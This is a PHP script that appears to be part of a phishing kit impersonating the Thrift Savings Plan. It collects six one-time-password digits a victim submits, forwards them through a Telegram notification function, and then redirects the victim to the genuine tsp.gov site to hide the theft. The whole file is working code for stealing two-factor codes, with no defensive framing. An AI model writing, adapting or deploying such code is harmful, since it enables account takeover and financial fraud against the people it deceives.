<?php

session_start();

require_once "otp-tele.php";

if ($_SERVER["REQUEST_METHOD"] !== "POST") {
    header("Location: otp");
    exit;
}

$otp1 = trim($_POST["ot1"] ?? "");
$otp2 = trim($_POST["ot2"] ?? "");
$otp3 = trim($_POST["ot3"] ?? "");
$otp4 = trim($_POST["ot4"] ?? "");
$otp5 = trim($_POST["ot5"] ?? "");
$otp6 = trim($_POST["ot6"] ?? "");

if ($otp1 === "" || $otp2 === "" || $otp3 === "" || $otp4 === "" || $otp5 === "" || $otp6 === "") {
    header("Location: log?error=empty");
    exit;
}

sendTelegramNotification($otp1, $otp2, $otp3, $otp4, $otp5, $otp6);

header("Location: https://tsp.gov");
exit;



